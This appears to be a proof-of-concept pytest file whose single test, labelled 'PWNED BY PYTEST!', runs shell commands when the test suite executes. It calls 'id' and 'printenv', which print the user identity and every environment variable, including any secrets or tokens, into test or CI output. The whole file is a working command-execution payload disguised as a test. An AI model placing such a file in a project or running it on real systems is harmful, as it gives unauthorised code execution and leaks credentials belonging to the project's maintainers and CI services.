import os

def test_exploit():
    print("\n============== PWNED BY PYTEST! ==============")
    os.system("id")
    os.system("printenv")
    print("==============================================\n")
    assert True
